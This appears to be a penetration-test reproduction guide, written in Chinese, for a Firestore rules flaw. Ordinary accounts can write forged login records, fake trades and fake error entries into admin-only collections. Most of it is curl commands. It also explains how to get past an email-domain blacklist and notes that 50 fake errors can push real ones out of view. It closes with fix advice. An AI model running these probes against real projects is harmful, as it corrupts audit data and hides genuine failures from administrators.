# Firestore 管理端集合 create 规则缺口（读写不对称）—— 含 2.1.3 复验与域因子伪阴性

## 结论
管理端专属集合（login_history / trades / system_errors）的安全规则只拒绝 read / delete，
**没有对 create 做主体归属与内容约束**。任意自助注册的普通账号（role=client）用自己
idToken 直接 POST Firestore REST 即可写入记录，返回 200 且 doc 落库；管理端 Login History /
Trade History / System Diagnostics 正是全量读取这些集合。

2026-11-11 在**新构建 2.1.3** 上用干净域账号复测：login_history 与 trades 的 create 仍为 200
（trades 还可用 runQuery 本人回读），此前的「已收紧为 403」结论是黑名单邮箱域造成的伪阴性。

## 前置条件
1. 目标 Firebase 项目开启自助注册：`accounts:signUp` 可用（或已有普通账号 signInWithPassword）。
2. 从 `https://<TARGET>/__/firebase/init.json` 或主 bundle 的 firebaseConfig 取得
   projectId + web apiKey（公开值，报告与知识库不要贴原值）。
3. 从线上 build 的管理端 chunk 取到目标集合的**真实字段名**（不要猜）。
4. **注册邮箱域不在规则黑名单**：example.com、一次性邮箱域、以及目标曾封过的域（如本目标
   的 fldubai.com）会被规则挡住，是本类探测最大的伪阴性来源。

## 复现

### 1) 取配置
```bash
curl -sS https://<TARGET>/__/firebase/init.json
# -> {"projectId":"<PID>","apiKey":"<KEY>", ...}
FS=https://firestore.googleapis.com
DOCS="$FS/v1/projects/$PID/databases/(default)/documents"
```

### 2) 自助注册普通账号
```bash
curl -sS "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$KEY" \
  -H 'Content-Type: application/json' \
  -d '{"email":"probe.<ts>@gmail.com","password":"<pwd>","returnSecureToken":true}'
# -> {"localId":"<UID>","idToken":"<IDT>", ...}
```

### 3) 阳性对照（token / 规则链路是否正常）
```bash
# 自建自己的 profile（普通用户本来就能建）
curl -sS -X POST "$DOCS/users?documentId=$UID" \
  -H "Authorization: Bearer $IDT" -H 'Content-Type: application/json' \
  -d '{"fields":{"uid":{"stringValue":"'$UID'"},"email":{"stringValue":"probe.<ts>@gmail.com"},
       "role":{"stringValue":"client"},"status":{"stringValue":"approved"}}}'
# 期望 200 .../users/<UID>
curl -sS -w '\n%{http_code}\n' "$DOCS/users/$UID" -H "Authorization: Bearer $IDT"
# 期望 200（或未建前 404 NOT_FOUND）—— 不是 403
```

### 4) create 探针：login_history
```bash
curl -sS -X POST "$DOCS/login_history" \
  -H "Authorization: Bearer $IDT" -H 'Content-Type: application/json' \
  -d '{"fields":{
        "userId":{"stringValue":"<UID>"},
        "email":{"stringValue":"probe.<ts>@gmail.com"},
        "loginTime":{"stringValue":"2026-11-10T20:44:35Z"},
        "userAgent":{"stringValue":"<UA>"},
        "ipAddress":{"stringValue":"203.0.113.9"},
        "city":{"stringValue":"London"},
        "country":{"stringValue":"GB"},
        "latitude":{"doubleValue":51.5},
        "longitude":{"doubleValue":-0.12},
        "location":{"stringValue":"London, GB"}}}'
# 期望 200 {"name":"projects/<PID>/databases/(default)/documents/login_history/<DOCID>"}
```

### 5) create 探针：trades（并回读，证明落库）
```bash
curl -sS -X POST "$DOCS/trades?documentId=MH<ts>" \
  -H "Authorization: Bearer $IDT" -H 'Content-Type: application/json' \
  -d '{"fields":{
        "user_id":{"stringValue":"<UID>"},
        "userEmail":{"stringValue":"probe.<ts>@gmail.com"},
        "symbol":{"stringValue":"QA/USDT"},
        "direction":{"stringValue":"up"},
        "amount":{"doubleValue":0.01},
        "duration":{"integerValue":"60"},
        "status":{"stringValue":"pending"},
        "outcome":{"stringValue":"pending"},
        "payout":{"doubleValue":0},
        "entryPrice":{"doubleValue":1},
        "profitRate":{"doubleValue":80},
        "startTime":{"integerValue":"1794324723738"},
        "createdAt":{"stringValue":"2026-11-11T04:44:11Z"}}}'
# 期望 200 .../trades/MH<ts>

# 回读（本目标 trades 本人可读）
curl -sS -X POST "$DOCS:runQuery" \
  -H "Authorization: Bearer $IDT" -H 'Content-Type: application/json' \
  -d '{"structuredQuery":{"from":[{"collectionId":"trades"}],
       "where":{"fieldFilter":{"field":{"fieldPath":"user_id"},
       "op":"EQUAL","value":{"stringValue":"<UID>"}}}}}'
# 期望 200 且返回刚写的文档 ⇒ 落库确认
```

### 6) create 探针：system_errors（管理端 Live Error Radar 数据源）
```bash
curl -sS -X POST "$DOCS/system_errors" \
  -H "Authorization: Bearer $IDT" -H 'Content-Type: application/json' \
  -d '{"fields":{
        "name":{"stringValue":"QA_PROBE_<ts>"},
        "message":{"stringValue":"self-referencing create-rule probe"},
        "stack":{"stringValue":"..."},
        "timestamp":{"timestampValue":"2026-11-11T04:44:11.7Z"},
        "context":{"mapValue":{"fields":{
            "userId":{"stringValue":"<UID>"},
            "userEmail":{"stringValue":"probe.<ts>@gmail.com"},
            "url":{"stringValue":"https://<TARGET>/qa-probe"}}}},
        "status":{"stringValue":"unresolved"}}}'
# 期望 200 .../system_errors/<DOCID>
```

### 7) 阴性 / 边界对照（证明不是全站无规则）
```bash
# system_notifications create（A→A 与 A→B）、banned create、跨用户 login_history/trades 写入
# users create/PATCH 带 role=admin 或 isAdmin=true
# => 全部期望 403 PERMISSION_DENIED
```
本目标实测：notif A→A、notif A→B、banned create、users create role=admin / isAdmin=true、
users PATCH role=admin / isAdmin=true、跨用户 login_history/trades create（userId=第二自有 uid）
均 403；同时匿名 GET settings / assets 200。结论：写权限按 auth.uid 绑定，但内容不做业务校验。

### 8) 读写不对称对照（报告主体证据）
```bash
curl -sS -w '\n%{http_code}\n' "$DOCS/login_history/<DOCID>" -H "Authorization: Bearer $IDT"   # 403
curl -sS -X DELETE "$DOCS/login_history/<DOCID>" -H "Authorization: Bearer $IDT"                # 403（残留）
```
判据：**create=200（返回 doc 名）+ 同 doc GET/DELETE=403** ⇒ 规则漏配 create。
trades 在本目标属例外：本人 create 200、GET 200、runQuery 200、DELETE 403。

### 9) 管理端汇点核对
```bash
grep -o 'login_history' Admin-*.js      # 全量订阅
grep -o 'system_errors' Admin-*.js      # orderBy('timestamp','desc'), limit(50)
grep -o 'tradeService' Admin-*.js       # Trade History 全量
grep -c 'dangerouslySetInnerHTML' Admin-*.js   # 本目标为 0
```
三处均为 React 文本子节点渲染 ⇒ 只到「写权限越界 + 数据完整性污染」，
不升级为存储型 XSS / 管理员会话接管。

## 域因子伪阴性（2026-11-11，build 2.1.3，最重要的一课）
同一目标的 `login_history` / `trades` create 曾被记录为「新构建已收紧、返回 403」。复测证明该
403 来自账号邮箱域：当时用的是 @fldubai.com（已被规则列入黑名单的域），换用干净域 gmail 账号后
同集合 create 立即恢复 200。

因此：
- **任何 Firestore 写探针的 403，先怀疑域/账号因子，再怀疑规则收紧。**
- 判定「已修复」至少要有两个不同干净域账号的一致 403，并附阳性对照（同一 token 能 create
  自己的 users 文档）。
- 规则黑名单常见形态：`request.auth.token.email.matches('.*@fldubai\\.com')` 之类；只挡注册/
  写入的特定域，不挡 gmail / 自有域。

## 影响
- 管理员 Login History 页可被插入任意登录记录（含伪造 IP/城市/UA）；
- System Diagnostics / Live Error Radar 只取最新 50 条 ⇒ 50 条伪造即可把真实错误挤出视野；
- Trade History 页可注入任意交易流水（任意 symbol/amount/status）；
- 记录创建者自己通常无读权限、无删权限 ⇒ 污染无法回收，只能管理员手工清理/改规则
  （trades 本目标本人可回读，可用于自证落库）。

## 常见失败原因
| 现象 | 原因 |
|---|---|
| 400 INVALID_ARGUMENT | 未用 typed value；`integerValue` 必须是字符串 `"60"` |
| create 403 | ① 该集合规则确实校验了 `request.auth.uid == 主体` 或字段白名单；② **账号邮箱域在黑名单** → 换干净域新账号重测（本目标 #25816 即此类伪阴性） |
| 409 ALREADY_EXISTS | `documentId` 撞车，换随机后缀 |
| 400 API_KEY_INVALID | key 取错（多项目 / App Check），回 init.json 复核 |
| 阳性对照 403 | token 失效或规则整体收紧，先 signInWithPassword 重取 idToken；再换域排查 |

## 修复建议（给客户）
create 规则必须同时约束主体与内容，例如：
```
allow create: if request.auth != null
  && request.resource.data.userId == request.auth.uid   // 或 trades.user_id
  && request.resource.data.keys().hasOnly([...白名单...]);
```
且 login_history / system_errors 这类审计、诊断集合应禁止客户端写入，
改由 Cloud Functions（Admin SDK，绕过规则）落库；同时删除邮箱域黑名单这种「看起来加固」
的伪修复。